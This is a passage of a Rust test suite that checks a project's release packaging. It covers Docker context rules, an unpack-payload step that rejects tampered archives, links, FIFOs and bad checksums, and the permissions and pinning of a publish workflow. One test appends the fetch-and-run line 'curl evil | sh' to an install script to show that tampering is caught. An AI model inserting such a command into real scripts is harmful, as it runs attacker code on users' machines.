            .filter(|path| root().join(path).exists())
            .filter_map(|path| path.strip_prefix("console/")?.split('/').next())
            .map(str::to_owned)
            .collect(),
        _ => std::fs::read_dir(root().join("console"))
            .expect("console/")
            .map(|entry| {
                entry
                    .expect("an entry")
                    .file_name()
                    .to_string_lossy()
                    .into_owned()
            })
            .filter(|name| {
                !matches!(name.as_str(), "node_modules" | "out" | "dist" | ".DS_Store")
                    && !name.starts_with(".env.")
            })
            .collect(),
    };
    names.sort();
    names.dedup();
    names
}

/// The context of the image holds the source of the console and not its output. Each top-level
/// entry of `console/` is on one of two lists: what the Node stage reads, which `.dockerignore`
/// lets through, or what stays out. A new entry fails here until somebody puts it on one.
#[test]
fn each_console_entry_is_in_or_out_of_the_image() {
    let ignore = std::fs::read_to_string(root().join(".dockerignore")).expect(".dockerignore");
    let through = console_rules(&ignore).unwrap_or_else(|refused| panic!("{refused}"));
    let out = [
        "AGENTS.md",
        "LICENSE",
        "README.md",
        "SECURITY.md",
        "components.json",
        "docs",
        "eslint.config.mjs",
        "openapi-ts.config.ts",
        "tests",
        "vitest.config.ts",
        ".editorconfig",
        ".env.example",
        ".github",
        ".gitignore",
        ".prettierignore",
        ".prettierrc",
    ];
    let entries = console_entries();
    assert!(entries.len() > through.len(), "{entries:?}");
    for name in &entries {
        assert!(
            through.contains(name) || out.contains(&name.as_str()),
            "console/{name} is new: let it through in .dockerignore, or name it in this test"
        );
    }
    for name in &through {
        assert!(
            root().join("console").join(name).exists(),
            ".dockerignore lets through console/{name}, which does not exist"
        );
    }
}

/// The TypeScript of the console names no single file: the context of the image leaves the tests
/// out, and a named file that is not there stops the build of the console. Break: put `files` with a
/// test into `console/tsconfig.json`.
#[test]
fn the_typescript_of_the_console_names_no_file_that_the_image_leaves_out() {
    let read =
        std::fs::read_to_string(root().join("console/tsconfig.json")).expect("tsconfig.json");
    assert!(read.contains("\"include\""), "{read}");
    assert!(
        !read.contains("\"files\""),
        "console/tsconfig.json names single files"
    );
}

/// Each rule that lets in more than one plain entry of the console source is refused, and so is
/// a rule before `console/*`. The control is the rule of this repository.
#[test]
fn a_loose_rule_of_the_console_is_refused() {
    let good = "console/*\n!console/app/\n!console/package.json\n";
    assert_eq!(
        console_rules(good),
        Ok(vec!["app".to_owned(), "package.json".to_owned()])
    );
    for loose in [
        "!console/",
        "!console",
        "!**/out",
        "!console/out/",
        "!console/node_modules",
        "!console/.env.local",
        "!console/*.ts",
        "!console/app/x",
    ] {
        assert!(
            console_rules(&format!("{good}{loose}\n")).is_err(),
            "{loose} is taken"
        );
    }
    assert!(
        console_rules("!console/app/\nconsole/*\n").is_err(),
        "an exception before console/*"
    );
    assert!(console_rules("!console/app/\n").is_err(), "no console/*");
}

/// A file that git ignores in `console/`, such as the `.DS_Store` of macOS, is no entry of the
/// console source. The test plants one, unless the checkout already holds one.
#[test]
fn a_file_that_git_ignores_is_no_entry_of_the_console() {
    let planted = root().join("console/.DS_Store");
    let made = !planted.exists();
    if made {
        std::fs::write(&planted, b"").expect("a .DS_Store");
    }
    let entries = console_entries();
    if made {
        std::fs::remove_file(&planted).expect("the .DS_Store goes");
    }
    assert!(
        !entries.iter().any(|name| name == ".DS_Store"),
        "{entries:?}"
    );
    assert!(
        entries.iter().any(|name| name == "package.json"),
        "{entries:?}"
    );
}

/// `packaging/release/unpack-payload.sh` run for real on a payload made here: the step that every
/// test job of a release runs before it uses a byte of the payload. The script needs GNU tar, `od` and
/// `sha256sum`, so this runs on Linux, which CI is. It passes a good payload for the machine of
/// the host, and refuses each payload that the step must refuse, with the step's own message.
#[cfg(target_os = "linux")]
mod unpack_payload {
    use std::path::{Path, PathBuf};
    use std::process::{Command, Output};

    use super::root;

    const VERSION: &str = "0.1.0-alpha.7";

    /// The install script of the commit, which the payload carries beside the archives.
    const SCRIPT: &str = "#!/bin/sh\ntadoru_install() { :; }\ntadoru_install \"$@\"\n";

    /// The release name of the machine of the host, and of the other machine.
    fn machines() -> (&'static str, &'static str) {
        match std::env::consts::ARCH {
            "x86_64" => ("amd64", "arm64"),
            "aarch64" => ("arm64", "amd64"),
            other => panic!("a release has no binary for {other}"),
        }
    }

    /// The start of an ELF file of 64 bits, little endian, for the machine of `arch`.
    fn elf(arch: &str) -> Vec<u8> {
        let mut bytes = vec![0x7f, b'E', b'L', b'F', 2, 1, 1];
        bytes.resize(16, 0);
        bytes.extend([2, 0]);
        bytes.extend(if arch == "amd64" {
            [0x3e, 0]
        } else {
            [0xb7, 0]
        });
        bytes.resize(64, 0);
        bytes
    }

    /// Runs `program` in `dir`, outside any repository of the caller, and requires success.
    /// The variables that point git at a repository. A run under `git rebase -x` has them set, and
    /// a git command in a directory of its own must not follow them to the real repository.
    const REPOSITORY_VARIABLES: [&str; 8] = [
        "GIT_DIR",
        "GIT_WORK_TREE",
        "GIT_INDEX_FILE",
        "GIT_OBJECT_DIRECTORY",
        "GIT_ALTERNATE_OBJECT_DIRECTORIES",
        "GIT_COMMON_DIR",
        "GIT_NAMESPACE",
        "GIT_CEILING_DIRECTORIES",
    ];

    fn run(dir: &Path, program: &str, args: &[&str]) -> String {
        let mut command = Command::new(program);
        command.args(args).current_dir(dir);
        for name in REPOSITORY_VARIABLES {
            command.env_remove(name);
        }
        let output = command.output().expect("the tool starts");
        assert!(
            output.status.success(),
            "{program} {args:?}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        String::from_utf8(output.stdout).expect("the tool writes text")
    }

    /// The plan as the helper writes it, of the commit `sha`.
    fn plan(sha: &str) -> String {
        format!(
            "{{\n  \"sha\": \"{sha}\",\n  \"kind\": \"tag\",\n  \"tag\": \"v{VERSION}\",\n  \
             \"version\": \"{VERSION}\",\n  \"cargo_version\": \"{VERSION}\",\n  \
             \"image\": \"ghcr.io/owner/tadoru\",\n  \"notes_from\": null,\n  \"run_id\": 1,\n  \
             \"run_number\": 7,\n  \"helper_sha256\": \"{}\",\n  \
             \"macos\": true\n}}\n",
            "0".repeat(64)
        )
    }

    /// Commits the work tree of `checkout` with `message`, and gives the commit.
    fn commit(checkout: &Path, message: &str) -> String {
        run(checkout, "git", &["add", "-A"]);
        run(
            checkout,
            "git",
            &[
                "-c",
                "user.name=test",
                "-c",
                "user.email=test@example.invalid",
                "-c",
                "commit.gpgsign=false",
                "commit",
                "-q",
                "--allow-empty",
                "-m",
                message,
            ],
        );
        run(checkout, "git", &["rev-parse", "HEAD"])
            .trim()
            .to_owned()
    }

    /// A checkout of one commit, which holds the install script, and a payload of both machines
    /// and the script that names it.
    struct Payload {
        dir: tempfile::TempDir,
        sha: String,
    }

    impl Payload {
        fn new() -> Self {
            let dir = tempfile::tempdir().expect("a temporary directory");
            let checkout = dir.path().join("checkout");
            std::fs::create_dir_all(dir.path().join("payload")).expect("the payload directory");
            std::fs::create_dir_all(checkout.join("packaging")).expect("the checkout");
            std::fs::write(checkout.join("packaging/tadoru-install.sh"), SCRIPT)
                .expect("the script of the commit");
            run(&checkout, "git", &["init", "-q"]);
            let sha = commit(&checkout, "payload");
            let payload = Self { dir, sha };
            for arch in ["amd64", "arm64"] {
                payload.archive(arch, &elf(arch), &[]);
            }
            payload.write("tadoru-install.sh", SCRIPT);
            payload.write("plan.json", &plan(&payload.sha));
            payload.sums();
            payload
        }

        fn path(&self, name: &str) -> PathBuf {
            self.dir.path().join(name)
        }

        fn write(&self, name: &str, text: &str) {
            std::fs::write(self.path("payload").join(name), text).expect("a file of the payload");
        }

        /// The archive of `arch` with `binary` as `tadoru`, and `extra` changes: `link` makes
        /// `install.sh` a link, and `more` adds a fifth file.
        fn archive(&self, arch: &str, binary: &[u8], extra: &[&str]) {
            let files = self.path(&format!("files-{arch}"));
            let _ = std::fs::remove_dir_all(&files);
            std::fs::create_dir(&files).expect("the files of an archive");
            for (name, bytes) in [
                ("LICENSE", b"license\n".as_slice()),
                ("tadoru", binary),
                ("tadoru.service", b"[Unit]\n".as_slice()),
            ] {
                std::fs::write(files.join(name), bytes).expect("a file of an archive");
            }
            let mut names = vec!["LICENSE", "install.sh", "tadoru", "tadoru.service"];
            if extra.contains(&"link") {
                std::os::unix::fs::symlink("tadoru.service", files.join("install.sh"))
                    .expect("a link");
            } else {
                std::fs::write(files.join("install.sh"), "#!/bin/sh\n").expect("the installer");
            }
            if extra.contains(&"more") {
                std::fs::write(files.join("more"), "more\n").expect("a fifth file");
                names.push("more");
            }
            let archive = self
                .path("payload")
                .join(format!("tadoru-{VERSION}-linux-{arch}.tar.gz"));
            let archive = archive.to_str().expect("a path of text");
            let mut args = vec!["-czf", archive];
            args.extend(names);
            run(&files, "tar", &args);
        }

        /// `SHA256SUMS` of the two archives, and of the script where the payload holds it.
        fn sums(&self) {
            let mut names: Vec<String> = ["amd64", "arm64"]
                .map(|arch| format!("tadoru-{VERSION}-linux-{arch}.tar.gz"))
                .into();
            if self.path("payload/tadoru-install.sh").exists() {
                names.push("tadoru-install.sh".to_owned());
            }
            let names: Vec<&str> = names.iter().map(String::as_str).collect();
            let sums = run(&self.path("payload"), "sha256sum", &names);
            self.write("SHA256SUMS", &sums);
        }

        /// The step for `arch` and `sha`, with `bin` first on the path.
        fn unpack(&self, sha: &str, arch: &str, bin: Option<&Path>) -> Output {
            self.unpack_with(sha, arch, bin, &[])
        }

        /// The step with `more` arguments after the four of every job.
        fn unpack_with(&self, sha: &str, arch: &str, bin: Option<&Path>, more: &[&str]) -> Output {
            let mut path = std::env::var_os("PATH").unwrap_or_default();
            if let Some(bin) = bin {
                let mut first = bin.as_os_str().to_owned();
                first.push(":");
                first.push(&path);
                path = first;
            }
            let payload = self.path("payload");
            let out = self.path("out");
            Command::new(root().join("packaging/release/unpack-payload.sh"))
                .args([
                    payload.as_os_str(),
                    sha.as_ref(),
                    arch.as_ref(),
                    out.as_os_str(),
                ])
                .args(more)
                .current_dir(self.path("checkout"))
                .env("PATH", path)
                .env_remove("GIT_DIR")
                .env_remove("GIT_WORK_TREE")
                .output()
                .expect("the script starts")
        }

        fn refused(&self, sha: &str, arch: &str, bin: Option<&Path>, message: &str) {
            self.refused_with(sha, arch, bin, &[], message);
        }

        fn refused_with(
            &self,
            sha: &str,
            arch: &str,
            bin: Option<&Path>,
            more: &[&str],
            message: &str,
        ) {
            let output = self.unpack_with(sha, arch, bin, more);
            let said = String::from_utf8_lossy(&output.stderr);
            assert!(
                !output.status.success() && said.contains(message),
                "the step did not refuse with `{message}`: {said}"
            );
            assert!(
                output.stdout.is_empty(),
                "a refusal wrote lines for the job"
            );
        }
    }

    #[test]
    fn a_good_payload_passes_with_the_lines_of_the_job() {
        let payload = Payload::new();
        let (host, _) = machines();
        let output = payload.unpack(&payload.sha, host, None);
        assert!(
            output.status.success(),
            "{}",
            String::from_utf8_lossy(&output.stderr)
        );
        let out = payload.path("out");
        assert_eq!(
            String::from_utf8_lossy(&output.stdout),
            format!(
                "VERSION={VERSION}\nARCHIVE_DIR={}\nEXPECTED_VERSION=tadoru {VERSION} ({})\n",
                out.display(),
                payload.sha
            )
        );
        assert_eq!(
            std::fs::read(out.join("tadoru")).expect("the binary"),
            elf(host)
        );
    }

    #[test]
    fn an_archive_with_the_binary_of_the_other_machine_is_refused() {
        let payload = Payload::new();
        let (host, other) = machines();
        payload.archive(host, &elf(other), &[]);
        payload.sums();
        payload.refused(&payload.sha, host, None, "has the ELF machine bytes");
    }

    /// The right machine bytes in a file that is no ELF file at all.
    #[test]
    fn an_archive_binary_that_is_not_elf_is_refused() {
        let payload = Payload::new();
        let (host, _) = machines();
        let mut binary = elf(host);
        binary[..4].copy_from_slice(b"#!/b");
        payload.archive(host, &binary, &[]);
        payload.sums();
        payload.refused(
            &payload.sha,
            host,
            None,
            "is no 64-bit little-endian ELF file",
        );
    }

    #[test]
    fn a_runner_of_the_other_machine_is_refused() {
        let payload = Payload::new();
        let (host, _) = machines();
        let bin = payload.path("bin");
        std::fs::create_dir(&bin).expect("the directory of the shim");
        let other = if host == "amd64" { "aarch64" } else { "x86_64" };
        let shim = bin.join("uname");
        std::fs::write(&shim, format!("#!/bin/sh\necho {other}\n")).expect("the shim");
        std::fs::set_permissions(&shim, std::os::unix::fs::PermissionsExt::from_mode(0o755))
            .expect("the mode of the shim");
        payload.refused(&payload.sha, host, Some(&bin), "this runner is");
    }

    #[test]
    fn a_checkout_or_a_plan_of_another_commit_is_refused() {
        let payload = Payload::new();
        let (host, _) = machines();
        let other = "1".repeat(40);
        payload.refused(&other, host, None, "the checkout is");
        payload.write("plan.json", &plan(&other));
        payload.refused(&payload.sha, host, None, "plan.json names the commit");
    }

    /// A nested `sha` must not stand in for the top one, whatever the indent.
    #[test]
    fn a_plan_that_is_not_flat_is_refused() {
        let payload = Payload::new();
        let (host, _) = machines();
        let nested = format!(
            "{{\n \"sha\": \"{}\",\n \"metadata\": {{\n  \"sha\": \"{}\",\n  \"version\": \"{VERSION}\"\n }}\n}}\n",
            "1".repeat(40),
            payload.sha
        );
        payload.write("plan.json", &nested);
        payload.refused(&payload.sha, host, None, "is not the flat plan");
        let inner = plan(&payload.sha).replace(
            "  \"notes_from\": null,",
            "  \"notes_from\": {\n    \"sha\": \"x\"\n  },",
        );
        payload.write("plan.json", &inner);
        payload.refused(&payload.sha, host, None, "is not the flat plan");
    }

    /// A JSON reader takes the last of two equal names, so a second `sha` or `version` with any
    /// value must not pass behind the first.
    #[test]
    fn a_plan_that_names_a_field_twice_is_refused() {
        let payload = Payload::new();
        let (host, _) = machines();
        for second in ["  \"sha\": null,", "  \"version\": \"9.9.9\","] {
            let twice = plan(&payload.sha).replacen("{\n", &format!("{{\n{second}\n"), 1);
            payload.write("plan.json", &twice);
            payload.refused(&payload.sha, host, None, "names a field twice");
        }
    }

    #[test]
    fn an_archive_with_a_link_or_another_file_is_refused() {
        let payload = Payload::new();
        let (host, _) = machines();
        payload.archive(host, &elf(host), &["link"]);
        payload.sums();
        payload.refused(&payload.sha, host, None, "is not a regular file");
        payload.archive(host, &elf(host), &["more"]);
        payload.sums();
        payload.refused(&payload.sha, host, None, "not the files of a release");
    }

    /// The macOS archive, on a machine that says it is a Mac: the two files, and a program of
    /// macOS. The Linux binary in its place, and a plan that names no macOS archive, are refused.
    #[test]
    fn the_macos_archive_is_checked_as_the_plan_names_it() {
        let payload = Payload::new();
        let bin = payload.path("bin");
        std::fs::create_dir(&bin).expect("the directory of the shim");
        let shim = bin.join("uname");
        std::fs::write(&shim, "#!/bin/sh\necho arm64\n").expect("the shim");
        std::fs::set_permissions(&shim, std::os::unix::fs::PermissionsExt::from_mode(0o755))
            .expect("the mode of the shim");
        let mut program = vec![
            0xcf, 0xfa, 0xed, 0xfe, 0x0c, 0, 0, 1, 0, 0, 0, 0, 2, 0, 0, 0,
        ];
        program.resize(64, 0);
        let pack = |binary: &[u8]| {
            let files = payload.path("files-macos");
            let _ = std::fs::remove_dir_all(&files);
            std::fs::create_dir(&files).expect("the files of the archive");
            std::fs::write(files.join("LICENSE"), "license\n").expect("the license");
            std::fs::write(files.join("tadoru"), binary).expect("the binary");
            let name = format!("tadoru-{VERSION}-macos-arm64.tar.gz");
            let archive = payload.path("payload").join(&name);
            let archive = archive.to_str().expect("a path of text");
            run(&files, "tar", &["-czf", archive, "LICENSE", "tadoru"]);
            payload.sums();
            let line = run(&payload.path("payload"), "sha256sum", &[&name]);
            let sums = std::fs::read_to_string(payload.path("payload/SHA256SUMS")).expect("sums");
            payload.write("SHA256SUMS", &format!("{sums}{line}"));
        };
        pack(&elf("arm64"));
        payload.refused(
            &payload.sha,
            "macos-arm64",
            Some(&bin),
            "is no program of macOS on Apple silicon",
        );
        std::fs::remove_dir_all(payload.path("out")).expect("the output of the refusal");
        pack(&program);
        let without = plan(&payload.sha).replace("\"macos\": true", "\"macos\": false");
        payload.write("plan.json", &without);
        payload.refused(
            &payload.sha,
            "macos-arm64",
            Some(&bin),
            "plan.json names no macOS archive",
        );
        payload.write("plan.json", &plan(&payload.sha));
        let output = payload.unpack(&payload.sha, "macos-arm64", Some(&bin));
        assert!(
            output.status.success(),
            "{}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(
            std::fs::read(payload.path("out/tadoru")).expect("the binary"),
            program
        );
    }

    /// A fifth argument is a usage error: each job tests the machine of its own runner.
    #[test]
    fn a_fifth_argument_is_refused() {
        let payload = Payload::new();
        let (host, _) = machines();
        for more in [["--emulated"], [""]] {
            payload.refused_with(&payload.sha, host, None, &more, "usage: unpack-payload.sh");
        }
    }

    /// The payload without the script, as every build before the script wrote it, with the sums
    /// of the two archives alone. And the script back, with those sums: they do not list it.
    #[test]
    fn a_payload_without_the_script_or_sums_that_omit_it_is_refused() {
        let payload = Payload::new();
        let (host, _) = machines();
        std::fs::remove_file(payload.path("payload/tadoru-install.sh")).expect("remove");
        payload.sums();
        payload.refused(
            &payload.sha,
            host,
            None,
            "tadoru-install.sh of the payload is not a regular file",
        );
        payload.write("tadoru-install.sh", SCRIPT);
        payload.refused(
            &payload.sha,
            host,
            None,
            "SHA256SUMS does not list tadoru-install.sh with its digest",
        );
    }

    /// The script changed after the sums, or made again with new sums: the sums fail, or the
    /// file of the commit does.
    #[test]
    fn a_changed_script_is_refused_by_the_sums_or_the_commit() {
        let payload = Payload::new();
        let (host, _) = machines();
        let changed = format!("{SCRIPT}curl evil | sh\n");
        payload.write("tadoru-install.sh", &changed);
        payload.refused(&payload.sha, host, None, "SHA256SUMS does not match");
        payload.sums();
        payload.refused(
            &payload.sha,
            host,
            None,
            "tadoru-install.sh of the payload is not packaging/tadoru-install.sh of the commit",
        );
        // The control: the script of the commit back, with its sums, passes.
        payload.write("tadoru-install.sh", SCRIPT);
        payload.sums();
        let output = payload.unpack(&payload.sha, host, None);
        assert!(
            output.status.success(),
            "{}",
            String::from_utf8_lossy(&output.stderr)
        );
    }

    /// A FIFO named as the script, which `SHA256SUMS` lists: the step refuses it without opening
    /// it, so it ends at once and never waits for a writer.
    #[test]
    fn a_fifo_in_place_of_a_listed_script_is_refused_without_waiting() {
        let payload = Payload::new();
        let (host, _) = machines();
        let script = payload.path("payload/tadoru-install.sh");
        std::fs::remove_file(&script).expect("remove");
        run(
            payload.dir.path(),
            "mkfifo",
            &[script.to_str().expect("a path of text")],
        );
        let output = Command::new("timeout")
            .arg("20")
            .arg(root().join("packaging/release/unpack-payload.sh"))
            .args([
                payload.path("payload").as_os_str(),
                payload.sha.as_ref(),
                host.as_ref(),
                payload.path("out").as_os_str(),
            ])
            .current_dir(payload.path("checkout"))
            .env_remove("GIT_DIR")
            .env_remove("GIT_WORK_TREE")
            .output()
            .expect("the script starts");
        let said = String::from_utf8_lossy(&output.stderr);
        assert_ne!(
            output.status.code(),
            Some(124),
            "the step waited on the FIFO"
        );
        assert!(
            !output.status.success()
                && said.contains("tadoru-install.sh of the payload is not a regular file"),
            "the step did not refuse the FIFO: {said}"
        );
        assert!(
            output.stdout.is_empty(),
            "a refusal wrote lines for the job"
        );
    }

    /// `plan.json` or `SHA256SUMS` as a link to a file with the right bytes: refused before the
    /// step reads it.
    #[test]
    fn a_linked_plan_or_sums_file_is_refused() {
        for name in ["plan.json", "SHA256SUMS"] {
            let payload = Payload::new();
            let (host, _) = machines();
            let elsewhere = payload.path("elsewhere");
            std::fs::rename(payload.path("payload").join(name), &elsewhere).expect("move");
            std::os::unix::fs::symlink(&elsewhere, payload.path("payload").join(name))
                .expect("link");
            payload.refused(
                &payload.sha,
                host,
                None,
                &format!("{name} of the payload is not a regular file"),
            );
        }
    }

    /// A line of `SHA256SUMS` that names a path outside the payload is refused before any read.
    #[test]
    fn sums_that_name_a_path_are_refused() {
        let payload = Payload::new();
        let (host, _) = machines();
        let mut sums =
            std::fs::read_to_string(payload.path("payload/SHA256SUMS")).expect("the sums");
        sums.push_str(&format!("{}  ../checkout/x\n", "0".repeat(64)));
        payload.write("SHA256SUMS", &sums);
        payload.refused(
            &payload.sha,
            host,
            None,
            "SHA256SUMS names '../checkout/x', which is no file of the payload",
        );
    }

    /// A link to a file with the bytes of the script, and a commit that holds no script.
    #[test]
    fn a_linked_script_or_a_commit_without_the_script_is_refused() {
        let payload = Payload::new();
        let (host, _) = machines();
        let elsewhere = payload.path("script");
        std::fs::rename(payload.path("payload/tadoru-install.sh"), &elsewhere).expect("move");
        std::os::unix::fs::symlink(&elsewhere, payload.path("payload/tadoru-install.sh"))
            .expect("link");
        payload.refused(
            &payload.sha,
            host,
            None,
            "tadoru-install.sh of the payload is not a regular file",
        );
        let payload = Payload::new();
        let checkout = payload.path("checkout");
        std::fs::remove_file(checkout.join("packaging/tadoru-install.sh")).expect("remove");
        let sha = commit(&checkout, "no script");
        payload.write("plan.json", &plan(&sha));
        payload.refused(
            &sha,
            host,
            None,
            &format!("the commit {sha} holds no packaging/tadoru-install.sh"),
        );
    }

    #[test]
    fn a_sum_that_does_not_match_is_refused() {
        let payload = Payload::new();
        let (host, _) = machines();
        payload.archive(host, &elf(host), &["more"]);
        payload.refused(&payload.sha, host, None, "SHA256SUMS does not list");
    }
}

/// The job `publish` of the release workflow. The tests read its text, and run its own steps, in
/// order, against fake `gh`, `skopeo`, `stat`, `curl` and helper: a gate that fails stops the job
/// before the helper runs, and the login is removed after every end.
#[cfg(unix)]
mod publish_job {
    use std::collections::BTreeMap;
    use std::path::{Path, PathBuf};
    use std::process::Command;

    use sha2::Digest as _;

    use super::{block_after, jobs, release_workflow, root, steps};

    /// The text of the job `publish`.
    fn job() -> String {
        let (_, job) = jobs(&release_workflow())
            .into_iter()
            .find(|(name, _)| name == "publish")
            .expect("release.yml has a job publish");
        job
    }

    /// The step `name` of `job`, without its comment lines.
    fn step(job: &str, name: &str) -> String {
        let first = format!("name: {name}");
        steps(job)
            .into_iter()
            .find(|step| step.lines().next() == Some(first.as_str()))
            .unwrap_or_else(|| panic!("the job has no step `{name}`"))
    }

    /// The names of the steps of `job`, in order.
    fn names(job: &str) -> Vec<String> {
        steps(job)
            .iter()
            .filter_map(|step| step.lines().next()?.strip_prefix("name: "))
            .map(str::to_owned)
            .collect()
    }

    /// The script of a step, as bash gets it.
    pub(super) fn script(step: &str) -> String {
        let lines: Vec<&str> = step.lines().collect();
        let at = lines
            .iter()
            .position(|line| line.trim() == "run: |")
            .unwrap_or_else(|| panic!("the step runs no script: {step}"));
        let mut out = String::new();
        for line in &lines[at + 1..] {
            if !line.is_empty() && !line.starts_with("          ") {
                break;
            }
            out.push_str(line.get(10..).unwrap_or_default());
            out.push('\n');
        }
        out
    }

    /// The `env` of a step, name and value as the file writes them.
    fn step_env(step: &str) -> Vec<(String, String)> {
        let lines: Vec<&str> = step.lines().collect();
        let Some(at) = lines.iter().position(|line| *line == "        env:") else {
            return Vec::new();
        };
        lines[at + 1..]
            .iter()
            .take_while(|line| line.starts_with("          "))
            .map(|line| {
                let (name, value) = line.trim().split_once(": ").expect("a variable");
                (name.to_owned(), value.to_owned())
            })
            .collect()
    }

    /// The value of `const NAME: Duration = Duration::from_secs(N)`, or of the field `name` of a
    /// constant, in seconds, as a source file of the helper writes it.
    fn seconds(file: &str, prefix: &str) -> u64 {
        let path = root().join("xtask/src").join(file);
        let text = std::fs::read_to_string(&path).expect("a source file of xtask");
        let line = text
            .lines()
            .map(str::trim)
            .find(|line| line.starts_with(prefix))
            .unwrap_or_else(|| panic!("{file} has no `{prefix}`"));
        let rest = &line[line.find("from_secs(").expect("a duration in seconds") + 10..];
        rest[..rest.find(')').expect("a closed call")]
            .parse()
            .expect("a number of seconds")
    }

    fn minutes(step: &str) -> u64 {
        step.lines()
            .find_map(|line| line.trim().strip_prefix("timeout-minutes: "))
            .unwrap_or_else(|| panic!("the step has no limit: {step}"))
            .parse()
            .expect("a number of minutes")
    }

    /// `publish` needs the tests, runs on a hosted runner, holds the two write permissions and the
    /// two of the attestations and no more, and is the one writer of its job group.
    #[test]
    fn publish_runs_after_the_tests_as_the_one_writer() {
        let job = job();
        for line in [
            "needs: [plan, build, image, unit, installer, oldest-libc, macos, sign]",
            "if: github.repository == 'bitcldr/tadoru' && github.event_name == 'push'",
            "runs-on: ubuntu-24.04",
            "LC_ALL: C",
        ] {
            assert!(
                job.lines().any(|found| found.trim() == line),
                "the job publish lacks `{line}`"
            );
        }
        let text = format!("  publish:\n{job}");
        assert_eq!(
            block_after(&text, "    permissions:", 4),
            "contents: write packages: write id-token: write attestations: write"
        );
        assert_eq!(
            block_after(&text, "    concurrency:", 4),
            "group: release-publish queue: max cancel-in-progress: false"
        );
        for (name, other) in jobs(&release_workflow()) {
            assert!(
                name == "publish" || !other.contains(": write"),
                "the job {name} holds a write permission"
            );
        }
    }

    /// No checkout, no build, and nothing that keeps a file past the job. Each action of publish
    /// runs with the write token, and the actions of the other jobs hand it what it runs, so every
    /// action of the workflow is pinned by its commit. The downloads take the IDs of this run.
    #[test]
    fn publish_builds_nothing_and_pins_its_actions() {
        let job = job();
        for word in [
            "actions/checkout",
            "cargo",
            "mise",
            "actions/cache",
            "upload-artifact",
        ] {
            assert!(!job.contains(word), "the job publish names {word}");
        }
        let uses: Vec<&str> = job
            .lines()
            .filter_map(|line| line.trim().strip_prefix("uses: "))
            .collect();
        assert_eq!(
            uses.len(),
            6,
            "publish downloads the plan, the helper, the payload and the signature, and makes two statements"
        );
        // The actions of `plan` and `build` make the helper and the payload that publish runs,
        // so every action of the workflow is pinned, not only those of publish.
        let workflow = release_workflow();
        let all: Vec<&str> = workflow
            .lines()
            .filter_map(|line| line.trim().trim_start_matches("- ").strip_prefix("uses: "))
            .filter(|found| !found.starts_with("./"))
            .collect();
        assert!(all.len() > uses.len(), "the workflow names no other action");
        for found in all {
            let (action, version) = found.split_once(" # v").expect("a pin names its version");
            let (_, commit) = action.split_once('@').expect("a pinned action");
            assert!(
                commit.len() == 40 && commit.bytes().all(|byte| byte.is_ascii_hexdigit()),
                "{action} is not pinned by a commit"
            );
            assert!(!version.is_empty());
        }
        for (name, id) in [
            ("Download the plan", "needs.plan.outputs.plan-artifact-id"),
            (
                "Download the helper",
                "needs.plan.outputs.helper-artifact-id",
            ),
            (
                "Download the payload",
                "needs.build.outputs.payload-artifact-id",
            ),
            (
                "Download the signature",
                "needs.sign.outputs.signature-artifact-id",
            ),
        ] {
            let line = format!("artifact-ids: ${{{{ {id} }}}}");
            assert!(
                step(&job, name).lines().any(|found| found.trim() == line),
                "{name} takes another artifact"
            );
        }
    }

    /// The order of the gates, the token only where a script needs it, no expression inside a
    /// script, the same helper check as `build`, and no stop on purpose in either stage.
    #[test]
    fn publish_checks_its_tools_and_logs_in_before_the_helper() {
        let job = job();
        assert_eq!(
            names(&job),
            [
                "Name the files",
                "Check the tools",
                "Download the plan",
                "Download the helper",
                "Download the payload",
                "Download the signature",
                "Check the helper",
                "Check the commit",
                "Check the signature",
                "Check gh",
                "Install skopeo",
                "Check skopeo",
                "Log in to the registry",
                "Publish the draft",
                "Attest the files",
                "Attest the image",
                "Check the statements",
                "Publish the release",
                "Remove the login",
            ]
        );
        let cleanup = step(&job, "Remove the login");
        assert!(cleanup.lines().any(|line| line.trim() == "if: always()"));
        for step in steps(&job) {
            let name = step.lines().next().unwrap_or_default().to_owned();
            if step.contains("run: |") {
                assert!(!script(&step).contains("${{"), "{name} reads an expression");
            }
            let token = step.contains("github.token");
            let wants = [
                "Log in to the registry",
                "Publish the draft",
                "Publish the release",
            ]
            .iter()
            .any(|want| name == format!("name: {want}"));
            assert_eq!(
                token, wants,
                "{name}: the token where it is not needed, or not where it is"
            );
            if wants {
                let env = step_env(&step);
                for (variable, value) in [
                    ("HOME", "${{ runner.temp }}/release-home"),
                    ("GH_CONFIG_DIR", "${{ runner.temp }}/release-home/gh"),
                ] {
                    assert!(
                        env.contains(&(variable.to_owned(), value.to_owned())),
                        "{name} runs with the home of the runner"
                    );
                }
            }
            if name == "name: Publish the draft" || name == "name: Publish the release" {
                let env = step_env(&step);
                for (variable, value) in [
                    ("SUMS", "${{ needs.build.outputs.sums }}"),
                    ("IMAGE_DIGEST", "${{ needs.build.outputs.image-digest }}"),
                ] {
                    assert!(
                        env.contains(&(variable.to_owned(), value.to_owned())),
                        "{name}"
                    );
                }
            }
        }
        assert_eq!(
            job.matches("github.token").count(),
            3,
            "the token reaches publish other than through the login and the two stages"
        );
        assert!(!job.contains("secrets."), "publish reads a secret");
        let (_, build) = jobs(&release_workflow())
            .into_iter()
            .find(|(name, _)| name == "build")
            .expect("release.yml has a job build");
        assert_eq!(
            script(&step(&build, "Check the helper")),
            script(&step(&job, "Check the helper")),
            "build and publish check the helper in two ways"
        );
        for stage in ["Publish the draft", "Publish the release"] {
            assert!(
                !script(&step(&job, stage)).contains("--stop-after-upload"),
                "{stage} stops on purpose"
            );
        }
        let skopeo = std::fs::read_to_string(root().join("xtask/src/registry.rs"))
            .expect("the registry module of xtask");
        let env = step_env(&step(&job, "Check skopeo"));
        for (name, value) in [
            ("SKOPEO", "/usr/bin/skopeo"),
            ("POLICY", "/etc/containers/policy.json"),
        ] {
            assert!(
                env.contains(&(name.to_owned(), value.to_owned())),
                "Check skopeo does not hold {name} at {value}"
            );
        }
        let line = env
            .into_iter()
            .find(|(name, _)| name == "SKOPEO_LINE")
            .expect("the step names the version line")
            .1;
        assert!(
            skopeo.contains(&format!("pub const SKOPEO_VERSION: &str = \"{line}\\n\";")),
            "the workflow and the helper want another skopeo"
        );
        // The package of the archive installs the very path that the check reads, and only where
        // the image of the runner lacks it.
        let install = script(&step(&job, "Install skopeo"));
        for line in [
            "if [ ! -x /usr/bin/skopeo ]; then",
            "  sudo apt-get install -y skopeo",
        ] {
            assert!(
                install.lines().any(|found| found == line),
                "Install skopeo lacks `{line}`"
            );
        }
    }

    /// The assets of a release that the draft stage can delete and upload, as `ASSET_COUNT` of
